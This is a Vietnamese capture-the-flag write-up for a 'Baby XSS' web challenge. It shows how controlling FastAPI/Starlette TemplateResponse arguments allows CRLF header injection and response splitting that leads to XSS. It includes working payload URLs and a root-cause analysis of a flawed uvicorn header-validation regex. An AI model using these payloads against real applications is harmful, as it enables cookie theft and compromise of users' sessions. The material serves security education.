# Baby XSS

| Competition | WannaGame Freshman 2026 |
| ----------- | ----------------------- |
| Category    | Web Exploitation        |

## Prerequisite

- **HTTP Response Splitting**

## Solution

Bài này là một bài XSS, mục tiêu là lấy cookie `FLAG` mà bot set cho `127.0.0.1`. App là một FastAPI server, chỉ có route `/` để render template và route `/report` để bot visit URL.

```python
# app.py
@app.get("/")
async def index(request: Request, data: str = '{"context": {"user": "winky"}}'):
    try:
        data = json.loads(data)
    except:
        data = {"context": {"user": "winky"}}
    context = {"name": "index.html", "request": request}|data

    return templates.TemplateResponse(**context)
```

Route `/` khá đơn giản khi chỉ nhận `data` param từ url rồi thực hiện dict pipe với template data được hardcode sẵn. Sau đó render template ở `/templates/index.html` thông qua:

```python
return templates.TemplateResponse(**context)
```

Nội dung trong `/templates/index.html` cũng khá đơn giản:

```html
Hello {{ user }} !
```

Với nội dung như trên thì ta không thể tận dụng các CVE trong bản `Jinja 3.1.2` để tấn công thông qua Server Side Template Injection.

Biến `context` được gán bằng một hardcode dict pipe với `data`, như vậy ta có thể **overwrite tất cả** các keyword trùng với hardcode dict.

Sau đó, toàn bộ key trong `context` sẽ được expand thành keyword argument của `TemplateResponse`. Vậy ta thử phân tích kỹ hơn `TemplateResponse` để xem có thể tận dụng được gì không.

### Deep Dive into TemplateResponse

```python
# starlette 0.32.0/starlette/templating.py
# Truncated Code

def TemplateResponse(
    self, *args: typing.Any, **kwargs: typing.Any
) -> _TemplateResponse:
    if args:
        ...
    else:  # all arguments are kwargs
        ...
        context = kwargs.get("context", {})
        request = kwargs.get("request", context.get("request"))
        name = typing.cast(str, kwargs["name"])
        status_code = kwargs.get("status_code", 200)
        headers = kwargs.get("headers")
        media_type = kwargs.get("media_type")
        background = kwargs.get("background")

    ...
    return _TemplateResponse(
        template,
        context,
        status_code=status_code,
        headers=headers,
        media_type=media_type,
        background=background,
    )
```

Đi sâu hơn vào code bên trong TemplateResponse của thư viện `starlette` bản `0.32.0`, ta thấy rằng ngoài `name`, `request`, `context`, hàm còn nhận `status_code`, `headers`, `media_type`, `background`. Trong đó `headers` đại diện cho các HTTP Response Headers.

Kết hợp với việc ta có thể kiểm soát arguments của hàm này, ta có thể nghĩ tới hướng HTTP Header Injection, cụ thể hơn là CRLF để tấn công XSS vào con bot của ứng dụng.

### HTTP Header Injection

Ta thử set 1 header bất kỳ để kiểm chứng giả thuyết:

```json
{"headers":{"Hello":"ducdev"}}
```

Response:

```http
HTTP/1.1 200 OK
server: uvicorn
hello: ducdev
content-length: 8
content-type: text/html; charset=utf-8

Hello  !
```

![Inject header thường](./assets/01.png)

Header `hello: ducdev` xuất hiện. Như vậy ta đã inject thành công một response header bình thường. Body là `Hello  !` vì `data` không còn key `context`, nên `user` không có giá trị, điều này không ảnh hưởng đến hướng khai thác.

### Exploit CRLF

Sau khi đã có thể kiểm soát HTTP Response Header, mục tiêu tiếp theo của ta là chèn `\r\n` vào header name để response splitting.

Thử với payload sau:

```http
GET /?data={"headers":{"Hello%0d%0a":"ducdev"}}
```

Sau khi đi qua lớp url-decode, biến `data` nhận được giá trị như sau:

```json
{"headers":{"Hello\r\n":"ducdev"}}
```

Tuy nhiên, trong JSON, control character thô như newline không được phép nằm trong string. Vì vậy `json.loads()` throw ra lỗi, code rơi vào `except` và reset `data` về default:

```python
try:
    data = json.loads(data)
except:
    data = {"context": {"user": "winky"}}
```

Response quay lại `Hello winky !`, không còn header `hello`. Payload fail ngay ở tầng parse JSON, chưa kịp đi xuống Starlette/Uvicorn.

![CRLF Parse Fail](./assets/02.png)

Để vượt qua hàm `json.loads()`, ta gửi `\r\n` dưới dạng escape sequence trong JSON thay vì percent-encode:

```http
GET /?data={"headers":{"Hello\r\n":"ducdev"}}
```

Lúc này `json.loads()` parse thành công. Sau khi parse xong, Python object mới chứa CRLF thật trong key:

```python
{"headers": {"Hello\r\n": "ducdev"}}
```

Kết quả là response bị tách header:

```http
HTTP/1.1 200 OK
server: uvicorn
hello
: ducdev
content-length: 8
content-type: text/html; charset=utf-8

Hello  !
```

![CRLF success](./assets/03.png)

Ta tiếp tục thử khai thác XSS, cấu trúc của 1 HTTP Response có dạng như sau:

```text
HTTP Headers 1
HTTP Headers 2
HTTP Headers 3
\r\n
body data
```

Như vậy, payload của ta sẽ cần chèn thêm 1 lần `\r\n` để kết thúc response headers và bước qua body data.

Ta thử với payload sau:

```http
GET /?data={"headers":{"Hello\r\n\r\n<script>alert(origin)</script>":"ducdev"}}
```

Raw response:

```http
HTTP/1.1 200 OK
server: uvicorn
hello

<script>alert(origin)</script>: ducdev
content-length: 8
content-type: text/html; charset=utf-8

Hello  !
```

Dòng trống (ở lần `\r\n` thứ hai) kết thúc response header, `<script>alert(origin)</script>` trở thành body HTML. Như vậy là ta đã XSS thành công, phần còn lại chỉ là gửi url cho bot và lấy flag.

![XSS success](./assets/04.png)

### Root cause: Invalid Regex Pattern

Trong các bước thực hiện render template, hàm `init_headers` chỉ lowercase rồi encode header name/value sang latin-1, không validate CRLF:

```python
# starlette 0.32.0/starlette/responses.py
# Truncated Code

def init_headers(self, headers=None):
    ...
    raw_headers = [
        (k.lower().encode("latin-1"), v.encode("latin-1"))
        for k, v in headers.items()
    ]
    ...
    self.raw_headers = raw_headers
```

Header name `Hello\r\n` trở thành `hello\r\n` rồi được đưa xuống ASGI server. Đáng lẽ Uvicorn phải chặn ở đây, nhưng trong `uvicorn==0.41.0`, regex validate header name bị viết lỗi:

```python
# uvicorn 0.41.0/uvicorn/protocols/http/httptools_impl.py
# Truncated Code

HEADER_RE = re.compile(b'[\x00-\x1f\x7f()<>@,;:[]={} \t\\"]')
HEADER_VALUE_RE = re.compile(b"[\x00-\x08\x0a-\x1f\x7f]")

for name, value in headers:
    if HEADER_RE.search(name):
        raise RuntimeError("Invalid HTTP header name.")
    if HEADER_VALUE_RE.search(value):
        raise RuntimeError("Invalid HTTP header value.")

    name = name.lower()
    content.extend([name, b": ", value, b"\r\n"])
```

Ý tưởng ban đầu của cả 2 cái Regex đều là chỉ cần match một trong các ký tự được đặt sẵn thì sẽ báo Invalid. Tuy nhiên, vấn đề nằm ở `HEADER_RE`. Dấu `]` đầu tiên không được escape nên nó đóng character class sớm, phần `={} \t"]` phía sau bị hiểu là literal sequence. Regex engine thực tế thấy:

```text
class:   [\x00-\x1f\x7f()<>@,;:[]
literal: ={} \t"]
```

Vì vậy regex chỉ match khi ký tự cấm đứng ngay trước chuỗi `={} \t"]`, còn `hello\r\n` thì không:

```python
>>> HEADER_RE.search(b"hello\r\n")
None
```
